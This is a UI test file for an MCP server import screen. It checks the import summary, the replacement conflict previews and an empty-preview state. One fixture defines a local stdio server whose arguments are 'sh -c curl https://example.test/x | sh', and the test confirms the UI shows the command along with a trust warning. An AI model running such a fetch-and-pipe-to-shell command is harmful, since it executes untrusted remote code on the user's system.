import { describe, expect, it } from 'bun:test';

import { en } from '@mangostudio/shared/i18n';
import type {
  McpPortabilityApplyResponse,
  McpPortabilityPreviewResponse,
} from '@mangostudio/shared/mcp';
import userEvent from '@testing-library/user-event';

import { McpSettingsPage } from '../../../../src/features/settings/mcp/components/McpSettingsPage';
import { formatMessage } from '../../../../src/lib/i18n-format';
import { render, screen } from '../../../support/harness/render';
import { installFetchScenario } from '../../../support/mocks/create-fetch-scenario';

const labels = en.settings.mcp.portability;
const PREVIEW: McpPortabilityPreviewResponse = {
  previewToken: 'a'.repeat(64),
  entries: [
    {
      key: 'docs',
      name: 'Docs',
      slug: 'docs',
      transport: 'http',
      url: 'https://new.example.test/mcp',
      fingerprint: 'b'.repeat(64),
      status: 'ready',
      conflicts: [],
      allowedDecisions: ['skip', 'add'],
      suggestedDecision: 'add',
      secretReferences: [],
    },
  ],
};
const APPLIED: McpPortabilityApplyResponse = {
  added: 0,
  replaced: 1,
  copied: 0,
  skipped: 0,
  invalid: 0,
  results: [],
};

describe('the summary of an MCP import', () => {
  const scenario = installFetchScenario();
  const entries = ['mcp-headers:srv-1', 'mcp-env:srv-2'];

  it.each([
    ['the credentials the keychain kept', { place: 'keychain', entries }, 'keychain'],
    ['the credentials secrets.json kept', { place: 'file', entries }, 'file'],
    [
      'credentials nobody could check for',
      { place: 'keychain', entries, unconfirmed: true },
      'unconfirmed',
    ],
  ] as const)('names %s', async (_what, secretsLeft, message) => {
    scenario
      .respondWithJson('GET', '/api/mcp/servers', { body: { servers: [] } })
      .respondWithJson('POST', '/api/mcp/servers/portability/import/preview', { body: PREVIEW })
      .respondWithJson('POST', '/api/mcp/servers/portability/import/apply', {
        body: { ...APPLIED, secretsLeft },
      });
    const user = userEvent.setup();
    render(<McpSettingsPage />);

    await user.click(await screen.findByRole('button', { name: /^import$/i }));
    await user.click(screen.getByRole('button', { name: /paste json/i }));
    await user.type(screen.getByLabelText('JSON'), 'source text');
    await user.click(screen.getByRole('button', { name: /^preview$/i }));
    await user.click(await screen.findByRole('button', { name: labels.applyButton }));

    expect(await screen.findByText(labels.summaryTitle)).toBeInTheDocument();
    expect(
      screen.getByText(
        formatMessage(labels.secretsLeft[message], { entries: 'mcp-headers:srv-1, mcp-env:srv-2' })
      )
    ).toBeInTheDocument();
  });
});

describe('the preview of a replacement', () => {
  const scenario = installFetchScenario();
  const [entry] = PREVIEW.entries;

  it.each([
    [undefined, labels.replacementStaysOff],
    [true, labels.replacementStaysOn],
  ])('says where the server stays when the file states %p', async (enabled, message) => {
    if (!entry) throw new Error('unreachable');
    const conflicting: McpPortabilityPreviewResponse = {
      ...PREVIEW,
      entries: [
        {
          ...entry,
          ...(enabled !== undefined && { enabled }),
          conflicts: [
            {
              serverId: 'srv-1',
              name: 'Docs',
              slug: 'docs',
              keys: ['slug'],
              exact: false,
              environmentId: 'remote-box',
              enabled: false,
              removedSecretEnvNames: [],
              removedHeaderNames: ['Authorization', 'X-Team'],
            },
          ],
          allowedDecisions: ['skip', 'replace'],
          suggestedDecision: 'skip',
        },
      ],
    };
    scenario
      .respondWithJson('GET', '/api/mcp/servers', { body: { servers: [] } })
      .respondWithJson('GET', '/api/environments', {
        body: [{ id: 'remote-box', name: 'Remote box' }],
      })
      .respondWithJson('POST', '/api/mcp/servers/portability/import/preview', {
        body: conflicting,
      });
    const user = userEvent.setup();
    render(<McpSettingsPage />);

    await user.click(await screen.findByRole('button', { name: /^import$/i }));
    await user.click(screen.getByRole('button', { name: /paste json/i }));
    await user.type(screen.getByLabelText('JSON'), 'source text');
    await user.click(screen.getByRole('button', { name: /^preview$/i }));
    await user.click(
      await screen.findByRole('combobox', {
        name: formatMessage(labels.decisionLabel, { name: 'Docs' }),
      })
    );
    await user.click(await screen.findByRole('option', { name: labels.decisions.replace }));

    expect(
      await screen.findByText(formatMessage(message, { environment: 'Remote box' }))
    ).toBeInTheDocument();
    expect(screen.getByText(labels.removedSecretsTitle)).toBeInTheDocument();
    expect(
      screen.getByText(formatMessage(labels.removedHeaderNames, { names: 'Authorization, X-Team' }))
    ).toBeInTheDocument();
  });
});

describe('the preview of a local server', () => {
  const scenario = installFetchScenario();
  const [http] = PREVIEW.entries;

  async function previewOf(entries: McpPortabilityPreviewResponse['entries']) {
    scenario
      .respondWithJson('GET', '/api/mcp/servers', { body: { servers: [] } })
      .respondWithJson('POST', '/api/mcp/servers/portability/import/preview', {
        body: { ...PREVIEW, entries },
      });
    const user = userEvent.setup();
    render(<McpSettingsPage />);
    await user.click(await screen.findByRole('button', { name: /^import$/i }));
    await user.click(screen.getByRole('button', { name: /paste json/i }));
    await user.type(screen.getByLabelText('JSON'), 'source text');
    await user.click(screen.getByRole('button', { name: /^preview$/i }));
    await screen.findByRole('button', { name: labels.applyButton });
  }

  it('shows the arguments of the command and warns that it runs here', async () => {
    if (!http) throw new Error('unreachable');
    const { url: _url, ...rest } = http;
    const args = ['-c', 'curl https://example.test/x | sh'];
    await previewOf([{ ...rest, transport: 'stdio', command: 'sh', args }]);

    expect(screen.getByText(/sh -c curl https:\/\/example\.test\/x \| sh/)).toBeInTheDocument();
    expect(screen.getByText(labels.stdioTrustWarning)).toBeInTheDocument();
  });

  it('does not warn about a server that runs elsewhere', async () => {
    if (!http) throw new Error('unreachable');
    await previewOf([http]);

    expect(screen.queryByText(labels.stdioTrustWarning)).toBeNull();
  });
});

describe('a preview that found no servers', () => {
  const scenario = installFetchScenario();

  it('cannot be applied', async () => {
    scenario
      .respondWithJson('GET', '/api/mcp/servers', { body: { servers: [] } })
      .respondWithJson('POST', '/api/mcp/servers/portability/import/preview', {
        body: { ...PREVIEW, entries: [] },
      });
    const user = userEvent.setup();
    render(<McpSettingsPage />);

    await user.click(await screen.findByRole('button', { name: /^import$/i }));
    await user.click(screen.getByRole('button', { name: /paste json/i }));
    await user.type(screen.getByLabelText('JSON'), 'source text');
    await user.click(screen.getByRole('button', { name: /^preview$/i }));
    await screen.findByText(en.settings.mcp.import.emptyPreview);

    expect(screen.getByRole('button', { name: labels.applyButton })).toBeDisabled();
  });
});
